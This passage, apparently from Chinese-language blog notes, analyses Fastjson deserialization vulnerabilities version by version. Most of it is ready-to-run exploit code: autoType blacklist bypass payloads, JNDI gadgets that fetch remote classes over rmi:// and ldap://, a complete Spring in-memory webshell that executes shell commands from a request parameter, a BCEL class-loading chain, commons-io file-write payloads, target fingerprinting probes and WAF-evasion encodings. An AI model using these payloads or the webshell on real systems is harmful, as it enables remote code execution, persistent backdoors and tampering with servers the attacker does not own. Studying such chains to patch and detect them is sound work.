加上JVM启动参数：-Dfastjson.parser.autoTypeAccept=org.example.
在fastjson.properties中添加：
fastjson.parser.autoTypeAccept=org.example.

//只有是true了 才可以在不匹配黑白名单的情况下走到loadClass里头
```

那么其实也就很简单，只要以`L`​开头，以`;`​结尾就可以绕过了，这也就是<=1.2.41的绕过方式

```java
package org.example;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.rowset.JdbcRowSetImpl;
public class Jdbc {
    public static void main(String[] args) throws Exception {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{" +
                "\"@type\":\"Lcom.sun.rowset.JdbcRowSetImpl;\"," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/nhdzhn\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130371.png)

​

‍

### fastjson=1.2.42

1.2.42相较于之前的版本，关键是在`ParserConfig.java`​中修改了以下两点

- 黑名单改为了hash值，防止绕过
- 对于传入的类名，删除开头`L`​和结尾的`;`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130659.png)

​

发现黑名单全是hash了

但是可以仔细查看这个check的逻辑

其实这里进行了一个加密的混淆 虽然说利用hash可以让我们不知道禁用了什么类，但是加密方式是有写`com.alibaba.fastjson.parser.ParserConfig#addDeny`​中的`com.alibaba.fastjson.util.TypeUtils#fnv1a_64`​，我们理论上可以遍历jar，字符串，类去碰撞得到这个hash的值。（因为常用的包是有限的）

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130840.png)

​

在上述的逻辑当中，看看GPT如何解释

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130041.png)

​

其实也可以看明白就是类似截取字符，把第一个字符跟倒数第一个字符进行截取(那么想到上一个版本的fastjson是`L`​跟`;`​，并且这个版本的黑名单是hash进行混淆了，并且也给出了加密的代码，所以说(牛子)很容易想到是先前的过滤，那么跟CTF一样，他过滤了一次，但是并没有过滤多次，所以双写绕过即可)

‍

```java
package org.example;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.rowset.JdbcRowSetImpl;
public class Jdbc {
    public static void main(String[] args) throws Exception {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{" +
                "\"@type\":\"LLcom.sun.rowset.JdbcRowSetImpl;;\"," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/nhdzhn\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130165.png)

​

‍

### fastjson=1.2.43

1.2.43版本修改了`checkAutoType()`​的部分代码，对于LL等开头结尾的字符串直接抛出异常。

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130448.png)

​

但他也没对`[`​进行限制啊？

我们可以通过`[{`​绕过，Payload如下

```java
package org.example;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.rowset.JdbcRowSetImpl;
public class Jdbc {
    public static void main(String[] args) throws Exception {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{" +
                "\"@type\":\"[com.sun.rowset.JdbcRowSetImpl\"[{," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/nhdzhn\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130621.png)

​

原理的话首先`[`​是可以进入loadclass的逻辑的，但是Java处理的时候是存在json解析有问题的所以进行了报错

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130854.png)

​

```java
Exception in thread "main" com.alibaba.fastjson.JSONException: exepct '[', but ,, pos 42, json : {"@type":"[com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/nhdzhn", "autoCommit":true}
```

那么看看GPT怎么说

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130041.png)

​

其实就是一个json字符串的解析，所以加上去就好了

加上后仍然报错，依旧是一一样的问题，所以加上`{`​即可

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130161.png)

​

‍

### fastjson1.2.25-1.2.47通杀

#### 影响版本

1.2.25-1.2.32:

未开启AutoTypeSupport时能成功利用

1.2.33-1.2.47:

无论是否开启AutoTypeSupport都能成功利用

‍

并且传入的是java.lang.class在下面也能绕过黑名单，重点还是看第二个键值解析。

‍

##### 1.2.25<=Fastjson<=1.2.32

先来继续查看这个`checkAutoType`​方法，因为没有开启AutoTypeSupport，所以就不会进入这个if黑白名单判断的逻辑，他就会有两种加载类的模式，如果说我们能够在这两种加载类的模式下把我们恶意类加载进去导致绕过了黑白名单，这是不是也是一种恶意类加载呢

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130402.png)

​

1. `TypeUtils.getClassFromMapping(typeName)`​ 这个mapping中找这个类

步进这个Mapping，得到mapping如下

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130543.png)

​

再步进一下mapping发现是一个private的实例化`ConcurrentHashMap`​对象

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130728.png)

​

那么由于知道这里是一个entry，所以就进行`mappings.put`​方法的搜索，发现在TypeUtils.loadClass 有调用到

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130880.png)

​

再次全局搜索看哪里调用了 `TypeUtils.loadClass()`​

存在5处调用

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130070.png)

​

但其实这五处全是

1. 要开启autoType
2. 类在白名单内
3. 传不了参数

最后在`com.alibaba.fastjson.serializer.MiscCodec.deserialze`​中分析

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130241.png)

​

发现是继承了 `ObjectSerializer`​ `ObjectDeserializer`​ 两个反序列化的父类

先看看调用的代码和传入的参数

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130413.png)

​

参数为 `strVal, parser.getConfig().getDefaultClassLoader()`​

先看看 `strVal`​ 是如何传入的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130602.png)

​

在这个266行当中可以看到代码为 `strVal = (String)objVal;`​

所以跟进一下`objVal`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130789.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130930.png)

​

然后整个链子也很清晰了，就是把我们在json中传入的val中的内容给到这个`strVal`​然后他会进行loadclass后载入mapping成为一个字符串的缓存，这样子就绕开了黑白名单限制了加载到缓存中以后，在下一次checkAutoType的时候，直接就返回了，绕过了检验的部分直接执行

‍

‍

‍

‍

‍

‍

2. `this.deserializers.findClass(typeName);`​ 去这里找这个类

如果上面的无法加载类则进入这个逻辑，从 `deserializers.findClass(typeName)`​ 中获取类

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130097.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130258.png)

​

确实是可以写入数据的，但是去找一下谁调用了`putDeserializer`​ 但似乎是找不到可控的调用点，所以关注点就应该在上述方法中

‍

‍

‍

‍

‍

‍

EXP

```java
import com.alibaba.fastjson.JSON;

public class Fastjson6 {
    public static void main(String[] args) throws Exception{
        String payload = "{\n" +
                "    \"a\":{\n" +
                "        \"@type\":\"java.lang.Class\",\n" +
                "        \"val\":\"com.sun.rowset.JdbcRowSetImpl\"\n" +
                "    },\n" +
                "    \"b\":{\n" +
                "        \"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\n" +
                "        \"dataSourceName\":\"rmi://127.0.0.1:1099/evilObject\",\n" +
                "        \"autoCommit\":true\n" +
                "    }\n" +
                "}";
        JSON.parse(payload);
    }
}
```

‍

‍

‍

##### 1.2.33<=Fastjson<=1.2.47

首先要思考一下为什么要分成两个部分？因为上面的版本开了`AutoTypeSupport`​ 是不成功的，而往后的版本是可以成功的，为什么呢？

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130400.png)

​

这一句话解释的非常清楚，就是说 在第一个键值载入缓存的

```java
TypeUtils.getClassFromMapping(typeName) == null
```

这一串是不成立的，但是在1.2.25-1.2.32之间，他们开启的`AutoTypeSupport`​的时候，并没有这个语句，从而导致了不论你载入缓存没有，都会进入黑名单，所以都会被ban掉，而不知道为什么反而后面的版本加上了所以直接绕过了

‍

‍

### fastjson<=1.2.68

<https://mp.weixin.qq.com/s/EXnXCy5NoGIgpFjRGfL3wQ>

<https://mp.weixin.qq.com/s/OvRyrWFZLGu3bAYhOPR4KA>

在这个版本当中官方修复了这个缓存的地方，

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130544.png)

​

但是他更新了一个 `safeMode`​ 如果开启了safeMode，那么autoType就会被完全禁止。不过在这个版本里默认是为false，后面的版本默认为true会直接抛出异常。 接着在下面的if中判断是否在期望类的黑名单中，而AutoCloseable不在黑名单中，所以给expectClassFlag赋值为true。

‍

来看一下这个checkAutoType函数

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130727.png)

​

### fastjson=1.2.62

```json
{"@type":"org.apache.xbean.propertyeditor.JndiConverter","AsText":"rmi://127.0.0.1:1099/exploit"}";
```

‍

### fastjson = 1.2.66

‍

```json
// 需要autotype true
{"@type":"org.apache.shiro.jndi.JndiObjectFactory","resourceName":"ldap://192.168.80.1:1389/Calc"}
{"@type":"br.com.anteros.dbcp.AnterosDBCPConfig","metricRegistry":"ldap://192.168.80.1:1389/Calc"}
{"@type":"org.apache.ignite.cache.jta.jndi.CacheJndiTmLookup","jndiNames":"ldap://192.168.80.1:1389/Calc"}
{"@type":"com.ibatis.sqlmap.engine.transaction.jta.JtaTransactionConfig","properties": {"@type":"java.util.Properties","UserTransaction":"ldap://192.168.80.1:1389/Calc"}}
```

‍

‍

‍

‍

‍

‍

## 信息的探测

### 版本探测

去掉花括号不闭合的话，是会把版本号给露出来的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130864.png)

​

源码中可以看到 当解析器没读到}时，在报错中就会把版本号一起带出

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130070.png)

​

以下探测是存在fastjson并且可以加载字节码情况

### 操作系统探测

```java
String osName = System.getProperty("os.name").toLowerCase();
System.out.println(osName);
if (osName.contains("nix") || osName.contains("nux") || osName.contains("mac"))
{
    Thread.sleep(3000);
} else if (osName.contains("win")) {
    Thread.sleep(6000);
} else {
    Thread.sleep(9000);
}
```

‍

### 中间件探测

```java
        Map<Thread, StackTraceElement[]> stackTraces = Thread.getAllStackTraces();
        for (Map.Entry<Thread, StackTraceElement[]> entry : stackTraces.entrySet()) {
            StackTraceElement[] stackTraceElements = entry.getValue();
            for (StackTraceElement element : stackTraceElements) {
// element.getClassName().contains("org.springframework.web"
                if (element.getClassName().contains("org.apache.catalina.core")) {
                    Thread.sleep(5000);
                    return;
                }
            }
        }
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130362.png)

​

‍

### 探测JDK版本

```java
// 获取 Java 版本
        String javaVersion = System.getProperty("java.version");
// 解析主版本号
        int majorVersion = Integer.parseInt(javaVersion.split("\\.")[1]);
// 进⾏版本判断
        switch (majorVersion) {
            case 5:
                Thread.sleep(1000);
                break;
            case 6:
                Thread.sleep(2000);
                break;
            case 7:
                Thread.sleep(3000);
                break;
            case 8:
                Thread.sleep(4000);
                break;
            default:
                Thread.sleep(5000);
                break;
```

‍

[记一次失败的Fastjson漏洞利用.pdf](assets/%E8%AE%B0%E4%B8%80%E6%AC%A1%E5%A4%B1%E8%B4%A5%E7%9A%84Fastjson%E6%BC%8F%E6%B4%9E%E5%88%A9%E7%94%A8-20231209135615-stythrp.pdf)

‍

## Fastjson 不出网利用

<https://xz.aliyun.com/t/12492#toc-3>

### TemplatesImpl

这种利用方式比较苛刻，需要parse或者parseObject第二个参数为`Feature.SupportNonPublicField`​，否则无法访问。 因为TemplatesImpl中`_bytecodes`​却是私有属性，`_name`​也是私有域，fastjson只能反序列化public

‍

这种怎么打不出网呢？

- 对静态资源写入内容

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130522.png)

​

- TemplatesImpl内存马

打spring内存马进去

```java
package com.exmple;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.context.request.ServletRequestAttributes;
import org.springframework.web.servlet.mvc.condition.PatternsRequestCondition;
import org.springframework.web.servlet.mvc.condition.RequestMethodsRequestCondition;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.PrintWriter;
import java.lang.reflect.Method;

//回显spring Controller内存马

public class TemplatesImplSpringController extends AbstractTranslet {
    public TemplatesImplSpringController() throws Exception{
        super();
        WebApplicationContext context = (WebApplicationContext) RequestContextHolder.
                currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

        RequestMappingHandlerMapping mappingHandlerMapping = context.getBean(RequestMappingHandlerMapping.class);
        Method method = Class.forName("org.springframework.web.servlet.handler.AbstractHandlerMethodMapping").getDeclaredMethod("getMappingRegistry");
        method.setAccessible(true);
        Method method2 = TemplatesImplSpringController.class.getMethod("test");
        PatternsRequestCondition url = new PatternsRequestCondition("/shell");
        RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
        RequestMappingInfo info = new RequestMappingInfo(url, ms, null, null, null, null, null);
        TemplatesImplSpringController inject = new TemplatesImplSpringController("aaa");
        mappingHandlerMapping.registerMapping(info, inject, method2);

    }
    public TemplatesImplSpringController(String aaa) {

    }
    public void test() throws Exception {
        HttpServletRequest request = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getRequest();
        HttpServletResponse response = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getResponse();

        try {
            String arg0 = request.getParameter("cmd");
            PrintWriter writer = response.getWriter();
            if (arg0 != null) {
                String o = "";
                java.lang.ProcessBuilder p;
                if (System.getProperty("os.name").toLowerCase().contains("win")) {
                    p = new java.lang.ProcessBuilder(new String[]{"cmd.exe", "/c", arg0});
                } else {
                    p = new java.lang.ProcessBuilder(new String[]{"/bin/sh", "-c", arg0});
                }
                java.util.Scanner c = new java.util.Scanner(p.start().getInputStream()).useDelimiter("\\A");
                o = c.hasNext() ? c.next() : o;
                c.close();
                writer.write(o);
                writer.flush();
                writer.close();
            } else {
                response.sendError(404);
            }
        } catch (Exception e) {
        }
    }
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    public static void main(String[] args) {
        try {
            new TemplatesImplSpringController();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

编译成class文件直接加载恶意类即可

‍

‍

‍

‍

### BasicDataSource(BCEL攻击)

(需要dbcp或tomcat-dbcp的依赖)

导入依赖

```xml
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-dbcp</artifactId>
    <version>9.0.63</version>
</dependency>
```

这条利用链主要是利用tomcat中`com.sun.org.apache.bcel.internal.util.ClassLoader#loadclass`​方法加载bcel字节码，之后调用defineClass进行加载字节码

先是判断了是否存在`$$BCEL$$`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130646.png)

​

然后进行 `createClass`​ 进行BECL的解码

‍

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130801.png)

​

‍

再看一下 `org.apache.tomcat.dbcp.dbcp2.BasicDataSource#getConnection`​方法中，这里调用了createDataSource方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130067.png)

​

跟进一下`createDataSource()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130274.png)

​

这里调用了`this.createConnectionFactory()`​ 再次跟进一下

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130444.png)

​

发现是把我们传入的东西作为参数调用了`createDriver`​方法执行，再次 跟进

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130615.png)

​

可以看到这里是`Class.forName`​将类加载进来，并且设置了`initialize`​参数为true【其实就是告诉Java虚拟机是否执⾏”类初始化而staic就是在类初始化加载的】而`Class.forName`​方法实际上也是调用的`CLassLoader`​ 来实现的。所以1和3都是可控的

发现最终在这行代码中 `driverFromCCL = Class.forName(driverClassName, true, driverClassLoader);`​ 将我们的BCEL语句直接被反射寻找类去加载

‍

那么后半段链子已经搞清楚了，现在目的就是搞清楚，是如何调用我们指定类的`getConnection`​呢？可是再来仔细看一下这个类

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130821.png)

​

`public Connection getConnection()` ​

他的返回值是 `Connection`​

`public interface Connection extends Wrapper, AutoCloseable {`​

并没有继承上述的五个啊，这就不符合他默认调用geter的方法了！

但这里就是一个fastjson的一个小trick了，如果在原先的json字符串上再套上一层`{}`​，就会吧原先的整体当做一个key来认为，来看一下poc

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130930.png)

​

可以发现 aaa为key 后面的为value，但是再套一层的话，就可以发现整体为key，value为bbb了，那么这么做的用意是什么呢？

‍

解释：

将这个 JSONObject 放在 JSON Key 的位置上，在 JSON 反序列化的时候，FastJson 会对 JSON Key 自动调用 toString() 方法：

在`DefaultJSONParser.java#parseObject`​中找到对key进行toString方法的调用

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130077.png)

​

而且JSONObject是Map的子类，当调用`toString`​的时候，会依次调用该类的getter方法获取值。然后会以字符串的形式输出出来。所以会调用到`getConnection`​方法

‍

EXP

```json
{
    {
        "aaa": {
                "@type": "org.apache.tomcat.dbcp.dbcp2.BasicDataSource",
            //这里是tomcat>8的poc，如果小于8的话用到的类是
            //org.apache.tomcat.dbcp.dbcp.BasicDataSource
                "driverClassLoader": {
                    "@type": "com.sun.org.apache.bcel.internal.util.ClassLoader"
                },
                "driverClassName": "$$BCEL$$$l$8b$I$A$..."
        }
    }: "bbb"
}
```

‍

恶意类

```java
public class Poc{
    public Poc(){
        try{
            Runtime.getRuntime().exec(new String[]{"open -a calculator"});
        } catch (Exception e) {
        }
    }

//输出BECL语句
package com.exmple;

import com.sun.org.apache.bcel.internal.classfile.Utility;

import java.io.BufferedWriter;
import java.io.FileWriter;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;

public  class Bcel {

    public static void main(String[] args) throws IOException {
        Path path = Paths.get("/Users/ajie/Desktop/fastjson/target/classes/com/exmple/Poc.class(绝对路径)");
        byte[] bytes = Files.readAllBytes(path);
        System.out.println(bytes.length);
        String result = Utility.encode(bytes,true);
        BufferedWriter bw = new BufferedWriter(new FileWriter("res.txt"));
        bw.write("$$BCEL$$" + result);
        bw.close();
    }
}
```

那么这条链子就结束，具体的用法跟TemplatesImpl链子差不多，可以加载恶意类的字节码来打内存马

‍

‍

### Commons-io 写文件/webshell

存在这个依赖

```xml
<dependency>
  <groupId>commons-io</groupId>
  <artifactId>commons-io</artifactId>
  <version>2.5</version>
</dependency>
```

‍

##### Jre8 原始poc

```json
{
    "x":{
        "@type":"java.lang.AutoCloseable",
        "@type":"sun.rmi.server.MarshalOutputStream",
        "out":{
            "@type":"java.util.zip.InflaterOutputStream",
            "out":{
                "@type":"java.io.FileOutputStream",
                "file":"/tmp/dest.txt",
                "append":false
            },
            "infl":{
                "input":"eJwL8nUyNDJSyCxWyEgtSgUAHKUENw=="
            },
            "bufLen":1048576
        },
        "protocolVersion":1
    }
}
```

‍

##### commons-io 2.0 - 2.6 版本：

‍

```json
{
  "x":{
    "@type":"com.alibaba.fastjson.JSONObject",
    "input":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.ReaderInputStream",
      "reader":{
        "@type":"org.apache.commons.io.input.CharSequenceReader",
        "charSequence":{"@type":"java.lang.String""aaaaaa...(长度要大于8192，实际写入前8192个字符)"
      },
      "charsetName":"UTF-8",
      "bufferSize":1024
    },
    "branch":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.output.WriterOutputStream",
      "writer":{
        "@type":"org.apache.commons.io.output.FileWriterWithEncoding",
        "file":"/tmp/pwned",
        "encoding":"UTF-8",
        "append": false
      },
      "charsetName":"UTF-8",
      "bufferSize": 1024,
      "writeImmediately": true
    },
    "trigger":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "is":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    },
    "trigger2":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "is":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    },
    "trigger3":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "is":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    }
  }
}
```

‍

##### commons-io 2.7 - 2.8.0 版本：

```json
{
  "x":{
    "@type":"com.alibaba.fastjson.JSONObject",
    "input":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.ReaderInputStream",
      "reader":{
        "@type":"org.apache.commons.io.input.CharSequenceReader",
        "charSequence":{"@type":"java.lang.String""aaaaaa...(长度要大于8192，实际写入前8192个字符)",
        "start":0,
        "end":2147483647
      },
      "charsetName":"UTF-8",
      "bufferSize":1024
    },
    "branch":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.output.WriterOutputStream",
      "writer":{
        "@type":"org.apache.commons.io.output.FileWriterWithEncoding",
        "file":"/tmp/pwned",
        "charsetName":"UTF-8",
        "append": false
      },
      "charsetName":"UTF-8",
      "bufferSize": 1024,
      "writeImmediately": true
    },
    "trigger":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "inputStream":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    },
    "trigger2":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "inputStream":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    },
    "trigger3":{
      "@type":"java.lang.AutoCloseable",
      "@type":"org.apache.commons.io.input.XmlStreamReader",
      "inputStream":{
        "@type":"org.apache.commons.io.input.TeeInputStream",
        "input":{
          "$ref":"$.input"
        },
        "branch":{
          "$ref":"$.branch"
        },
        "closeBranch": true
      },
      "httpContentType":"text/xml",
      "lenient":false,
      "defaultEncoding":"UTF-8"
    }
  }
```

‍

### C3P0二次序列化 之 hex序列化字节加载器

‍

‍

‍

‍

## $ref

ref是fastjson特有的JSONPath语法，用来引用之前出现的对象

‍

因为调用geter是有限制的，对于不满足getter的方法的时候我们该怎么解决呢？当fastjson>=1.2.36的时候，可以使用`$ref`​方式调用getter

举个例子

```java
public class test {
    private String cmd;

    public void setCmd(String cmd) {
        System.out.println("seter call");
        this.cmd = cmd;
    }

    public String getCmd() throws IOException {
        System.out.println("geter call");
        Runtime.getRuntime().exec(cmd);
        return cmd;
    }
}
```

‍

```java
public class ref_fastjson {
    public static void main(String[] args) {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "[{\"@type\":\"org.example.Test\",\"cmd\":\"calc\"},{\"$ref\":\"$[0].cmd\"}]";
        JSON.parse(payload);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130245.png)

​

这其实不就是一个数组吗，fastjson解析到`$ref`​会判断为是一个引用，`$[0]`​表示的是数组里的第一个元素，则`$[0].cmd`​表示的是获取第一个元素的cmd属性的值。

‍

进来后并没有处理什么，而是跟进`handleResovleTask`​ 代码仅仅只是给他赋多了一个属性

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130461.png)

​

然后会获取`ref`​这个key的value，然后吧这两个值作为参数传入`JSONPath.eval`​中

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130671.png)

​

然后将value的值再次eval

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130865.png)

​

这里有一个`init()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130048.png)

​

跟进后发现不满足条件走了下面代码

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130161.png)

​

注意看`explain()`​函数，这个函数的作用是把$ref的value解析成segment，Segment是定义在JSONPath类的一个interface，然后explain()会把一个完整的JSONPath拆分成小的处理逻辑 最终`JSONPath.eval`​ 最终会调用到`getPropertyValue`​ 函数，会尝试调用fieldInfo的get函数或者用反射的方式调用getter

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130293.png)

​

‍

‍

‍

‍

‍

‍

‍

‍

‍

‍

‍

## Fastjson 关键字绕过

查看 `fastjson-1.2.24.jar!\com\alibaba\fastjson\parser\JSONLexerBase.java`​

可以找到 `JSONLexerBase.scanSymbol`​这个函数是fastjson用来处理json字符串的函数

也可以发现存在以下特殊代码

```java
case 'u':
    char c1 = this.next();
    char c2 = this.next();
    char c3 = this.next();
    char c4 = this.next();
    int val = Integer.parseInt(new String(new char[]{c1, c2, c3, c4}), 16);
    hash = 31 * hash + val;
    this.putChar((char)val);
    break;

case 'x':
    char x1 = this.ch = this.next();
    x2 = this.ch = this.next();
    int x_val = digits[x1] * 16 + digits[x2];
    char x_char = (char)x_val;
    hash = 31 * hash + x_char;
    this.putChar(x_char);
```

当输入的字符是形如`\u`​或者`\x`​的情况下fastjson是会对其进行解码操作的,fastjson支持字符串的Unicode编码和十六进制编码 所以默认情况下是可以通过unicode编码和16进制来进行绕过的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130474.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130693.png)

​

‍

## Fastjson绕waf

##### 结合Feature词法分析器进行混淆绕过

FastJson在序列化和反序列化的过程中提供了很多特性,例如Feature.DisableFieldSmartMatch。如果没有选择该Feature,那么在反序列的过程中，FastJson会自动把下划线命名的Json字符串转化到驼峰式命名的Java对象字段中

会存在以下的一些Feature语法

```java
features |= Feature.AutoCloseSource.getMask();
features |= Feature.InternFieldNames.getMask();
features |= Feature.UseBigDecimal.getMask();
features |= Feature.AllowUnQuotedFieldNames.getMask();
features |= Feature.AllowSingleQuotes.getMask();
features |= Feature.AllowArbitraryCommas.getMask();
features |= Feature.SortFeidFastMatch.getMask();
features |= Feature.IgnoreNotMatch.getMask();
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130865.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130089.png)

​

```java
/*\u001a{/*y4tacker*/"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/Exploit", "autoCommit":true}*/
```

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130258.png)

​

‍

5. Content-Type设置为通配符`*/*`​来绕过相关的检查

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130398.png)

​

‍

## EXP

1.2.24

##### <=1.2.24

‍

```java
import com.alibaba.fastjson.JSON;

public class Fastjson_Jdbc_RMI {
    public static void main(String[] args) {
        String payload = "{" +
                "\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/badClassName\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

‍

```java
    String payload = "{" +
            "\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\"," +
            "\"_outputProperties\":\"{ }\", " +
            "\"_name\":\"a.b\" " +
"\"_tfactory\":\"{ }\", " +
"\"_bytecodes\":[\"base64\"] "+
            "}";
```

‍

